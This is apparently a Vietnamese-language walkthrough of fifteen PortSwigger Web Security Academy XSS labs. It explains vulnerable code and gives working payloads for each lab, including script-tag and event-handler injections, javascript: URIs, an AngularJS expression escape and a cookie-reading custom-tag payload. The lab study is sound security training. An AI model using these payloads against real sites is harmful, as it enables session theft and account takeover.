# Cross-Site Scripting (XSS)

---

## 1. Reflected XSS into HTML Context with Nothing Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded

Giá trị tham số `search` được phản chiếu trực tiếp vào HTML (ví dụ trong thẻ `<h1>`) mà không mã hóa, cho phép trình duyệt thực thi mã JavaScript chèn vào.

* Payload cơ bản:
  ```html
  <script>alert(1)</script>
  ```
* Kích hoạt theo sự kiện người dùng:
  ```html
  <input onclick="alert(1)"></input>
  ```
  ```html
  <img src="[https://i1-vnexpress.vnecdn.net/2025/07/27/dji-0374-1753582332-8755-1753582799.jpg?w=680&h=408&q=100&dpr=1&fit=crop&s=InlKNUQhVj0iRa46bozmwA](https://i1-vnexpress.vnecdn.net/2025/07/27/dji-0374-1753582332-8755-1753582799.jpg?w=680&h=408&q=100&dpr=1&fit=crop&s=InlKNUQhVj0iRa46bozmwA)" onmouseover="alert(1)">
  ```

![image1](./images/image1.png)

![image2](./images/image2.png)

![image3](./images/image3.png)

![image4](./images/image4.png)

![image5](./images/image5.png)

![image6](./images/image6.png)

![image7](./images/image7.png)

![image8](./images/image8.png)

---

## 2. Stored XSS into HTML Context with Nothing Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded

Nội dung bình luận được lưu trữ phía máy chủ và hiển thị lại cho người xem mà không qua mã hóa/lọc an toàn, khiến mã thực thi mỗi khi trang bài viết chứa bình luận được tải.

```html
<script>alert(1)</script>
```

![image9](./images/image9.png)

![image10](./images/image10.png)

![image11](./images/image11.png)

![image12](./images/image12.png)

---

## 3. DOM XSS in `document.write` Sink Using Source `location.search`

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink

Dữ liệu từ `location.search` (`search`) được đưa vào `document.write()` để tạo chuỗi HTML. Cần thoát khỏi ngữ cảnh thuộc tính/thẻ hiện tại trước khi chèn mã:

```javascript
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}

var query = (new URLSearchParams(window.location.search)).get('search');

if(query) {
    trackSearch(query);
}
```

Payload ví dụ:
```html
"><script>alert(1)</script><"
```

![image13](./images/image13.png)

![image14](./images/image14.png)

![image15](./images/image15.png)

![image16](./images/image16.png)

![image17](./images/image17.png)

![image18](./images/image18.png)

---

## 4. DOM XSS in `innerHTML` Sink Using Source `location.search`

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink

Gán trực tiếp dữ liệu từ `location.search` vào `innerHTML`:

```javascript
function doSearchQuery(query) {
    document.getElementById('searchMessage').innerHTML = query;
}

var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    doSearchQuery(query);
}
```

Các thẻ `<script>` chèn qua `innerHTML` không thực thi theo cách thông thường, có thể dùng event handler trên thẻ hợp lệ (ví dụ `onerror` trên `<img>`):

```html
<img src=1 onerror=alert(1)>
```

![image19](./images/image19.png)

![image20](./images/image20.png)

![image21](./images/image21.png)

---

## 5. DOM XSS in jQuery Anchor `href` Attribute Sink Using `location.search` Source

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink

Tham số `returnPath` từ `location.search` được gán vào thuộc tính `href` của phần tử `#backLink`:

```javascript
$(function() {$('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));});
```

Sử dụng URI scheme `javascript:` để thực thi mã khi người dùng nhấp liên kết:

```text
javascript:alert(1)
```

![image22](./images/image22.png)

![image23](./images/image23.png)

![image24](./images/image24.png)

![image25](./images/image25.png)

![image26](./images/image26.png)

![image27](./images/image27.png)

![image28](./images/image28.png)

![image29](./images/image29.png)

---

## 6. DOM XSS in jQuery Selector Sink Using a `hashchange` Event

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event

Khi `location.hash` thay đổi, giá trị sau `#` được giải mã và đưa trực tiếp vào bộ chọn jQuery `$()`, có thể dẫn tới DOM XSS nếu truyền selector/payload phù hợp:

```javascript
$(window).on('hashchange', function(){
    var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
    if (post) post.get(0).scrollIntoView();
});
```

Ví dụ khai thác qua `iframe` kích hoạt sự kiện `onload` thay đổi hash và gọi `print()`:

```html
<iframe src="[https://0a9400170337df8580a7c175004d00b3.web-security-academy.net/#](https://0a9400170337df8580a7c175004d00b3.web-security-academy.net/#)" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

![image30](./images/image30.png)

![image31](./images/image31.png)

![image32](./images/image32.png)

![image33](./images/image33.png)

![image34](./images/image34.png)

![image35](./images/image35.png)

![image36](./images/image36.png)

![image37](./images/image37.png)

![image38](./images/image38.png)

![image39](./images/image39.png)

![image40](./images/image40.png)

![image41](./images/image41.png)

---

## 7. Reflected XSS into Attribute with Angle Brackets HTML-Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded

Khi `<` và `>` bị mã hóa HTML nhưng đầu vào nằm trong thuộc tính HTML không được cô lập đúng cách, có thể thoát khỏi giá trị thuộc tính và chèn event handler:

```text
" onmouseover="alert(1)
```

![image42](./images/image42.png)

![image43](./images/image43.png)

---

## 8. Stored XSS into Anchor `href` Attribute with Double Quotes HTML-Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded

Dù dấu ngoặc kép bị mã hóa HTML, nếu giá trị điền vào `href` vẫn cho phép lược đồ `javascript:`, mã sẽ chạy khi người dùng bấm vào liên kết:

```text
javascript:alert(1)
```

![image44](./images/image44.png)

![image45](./images/image45.png)

![image46](./images/image46.png)

![image47](./images/image47.png)

![image48](./images/image48.png)

---

## 9. Reflected XSS into a JavaScript String with Angle Brackets HTML-Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded

Khi đầu vào phản chiếu bên trong chuỗi JavaScript trong thẻ `<script>`, có thể đóng chuỗi hiện tại và chèn câu lệnh JavaScript:

```javascript
<script>
    var searchTerms = ''-alert(1)-'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

Ví dụ payload:
```javascript
';alert(1)//
```

![image49](./images/image49.png)

![image50](./images/image50.png)

---

## 10. DOM XSS in `document.write` Sink Using Source `location.search` Inside a `select` Element

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element

Tham số `storeId` được đưa vào chuỗi tạo thẻ `<option>` bên trong `<select>` thông qua `document.write()`:

```javascript
<script>
    var stores = ["London","Paris","Milan"];
    var store = (new URLSearchParams(window.location.search)).get('storeId');
    document.write('<select name="storeId">');
    if(store) {
        document.write('<option selected>'+store+'</option>');
    }
    for(var i=0;i<stores.length;i++) {
        if(stores[i] === store) {
            continue;
        }
        document.write('<option>'+stores[i]+'</option>');
    }
    document.write('</select>');
</script>
```

Thoát khỏi ngữ cảnh thẻ/phần tử hiện tại để chèn payload:
```html
"><script>alert(1)</script><"
```

![image51](./images/image51.png)

![image52](./images/image52.png)

![image53](./images/image53.png)

![image54](./images/image54.png)

---

## 11. DOM XSS in AngularJS Expression with Angle Brackets and Double Quotes HTML-Encoded

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression

Khi `<` và `>` bị mã hóa nhưng dữ liệu nằm trong vùng được AngularJS biên dịch (có `ng-app` hoặc directive liên quan), biểu thức bên trong `{{...}}` có thể được đánh giá:

```text
{{$on.constructor('alert(1)')()}}
```

![image55](./images/image55.png)

![image56](./images/image56.png)

![image57](./images/image57.png)

![image58](./images/image58.png)

---

## 12. Reflected DOM XSS

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected

Dữ liệu từ request được server phản chiếu lại (ví dụ trong phản hồi JSON) và script phía client xử lý thiếu an toàn trước khi đưa vào sink nguy hiểm như `eval()`:

```javascript
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
...
```

Ví dụ payload thoát chuỗi và cấu trúc JSON/JS:
```javascript
\"-alert(1)}//
```

![image59](./images/image59.png)

![image60](./images/image60.png)

![image61](./images/image61.png)

![image62](./images/image62.png)

![image63](./images/image63.png)

![image64](./images/image64.png)

![image65](./images/image65.png)

![image66](./images/image66.png)

![image67](./images/image67.png)

![image68](./images/image68.png)

![image69](./images/image69.png)

---

## 13. Stored DOM XSS

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored

Dữ liệu được lưu trữ và tải lại qua JSON, sau đó đưa vào DOM thông qua hàm xử lý chuỗi/HTML phía client:

```javascript
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```

Khi `String.prototype.replace()` dùng chuỗi thay thế thay vì regex global (`/g`), chỉ lần xuất hiện đầu tiên bị thay thế; các cặp dấu `<` / `>` tiếp theo có thể giữ nguyên tùy theo cách nối/hiển thị:

```html
<><img src=1 onerror=alert(1)>
```

![image70](./images/image70.png)

![image71](./images/image71.png)

![image72](./images/image72.png)

![image73](./images/image73.png)

---

## 14. Reflected XSS into HTML Context with All Tags Blocked Except Custom Ones

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked

Khi các thẻ HTML chuẩn bị chặn nhưng custom tag vẫn được phép, kết hợp custom tag với sự kiện focus (`autofocus` / `onfocus` + `tabindex`) hoặc điều hướng có thể kích hoạt mã:

```javascript
location = '[https://0aea00bb035dbf3b80569e4e003d003f.web-security-academy.net/?search=](https://0aea00bb035dbf3b80569e4e003d003f.web-security-academy.net/?search=)<xss id=x onfocus=alert(document.cookie) tabindex=1>#x';
```

![image74](./images/image74.png)

![image75](./images/image75.png)

![image76](./images/image76.png)

![image77](./images/image77.png)

![image78](./images/image78.png)

![image79](./images/image79.png)

---

## 15. Reflected XSS into HTML Context with Most Tags and Attributes Blocked

* **Lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked

Khi WAF lọc nhiều thẻ và thuộc tính phổ biến, cần rà soát từng tag và event/attribute được phép (ví dụ dùng Intruder/danh sách tag & event) để tìm tổ hợp vượt lọc gọi hàm mục tiêu như `print()`.

![image80](./images/image80.png)

![image81](./images/image81.png)

![image82](./images/image82.png)
